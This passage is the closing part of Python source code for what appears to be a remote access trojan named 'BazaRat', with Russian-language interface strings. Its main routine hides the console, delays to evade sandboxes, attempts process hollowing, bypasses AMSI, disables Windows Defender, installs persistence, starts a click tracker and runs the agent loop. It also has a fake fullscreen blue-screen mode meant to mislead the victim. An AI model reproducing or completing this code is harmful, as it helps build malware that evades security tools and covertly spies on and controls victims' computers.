                 wraplength=440, justify="left").pack(anchor="w", padx=18, pady=8)
        tk.Button(r, text="ОК", command=r.destroy, bg="#2563eb", fg="white",
                  relief="flat", padx=18).pack(pady=12)
        r.mainloop()
        return True
    if sys.argv[1] == "--bsod":
        import tkinter as tk
        r = tk.Tk()
        r.attributes("-fullscreen", True)
        r.configure(bg="#0078D7")
        r.attributes("-topmost", True)
        r.config(cursor="none")
        txt = ("\n\n:(\n\nВыполняется сборка BazaRat...\n\n"
               "Готово: 13%\n\nКод ошибки: BAZA_RAT_0xDEAD")
        tk.Label(r, text=txt, font=("Segoe UI", 26), fg="white", bg="#0078D7",
                 justify="center").pack(expand=True)
        tk.Button(r, text="Закрыть", command=r.destroy).pack(pady=30)
        r.mainloop()
        return True
    return False


def main():
    if handle_frozen_modes():
        return
    if getattr(sys, "frozen", False):
        hide_console()

    is_child = "--child" in sys.argv

    try:
        if not single_instance():
            time.sleep(1.5)
    except Exception:
        pass

    agent = Agent()

    if not is_child:
        anti_sandbox_delay()
        try:
            agent.stealth.process_hollowing(relaunch=True)
        except Exception as exc:
            Log.send(f"hollowing: {exc}", "err")

    try:
        agent.stealth.bypass_amsi()
        agent.stealth.disable_defender()
        agent.stealth.persist()
        agent.stealth.protection_status()
    except Exception as exc:
        Log.send(f"init stealth: {exc}", "err")

    try:
        agent.clicks.start()
    except Exception as exc:
        Log.send(f"click tracker: {exc}", "err")

    try:
        agent.run()
    except KeyboardInterrupt:
        pass
    except Exception as exc:
        Log.send(f"fatal: {exc}", "err")
        Log.send(traceback.format_exc(), "err")


if __name__ == "__main__":
    main()
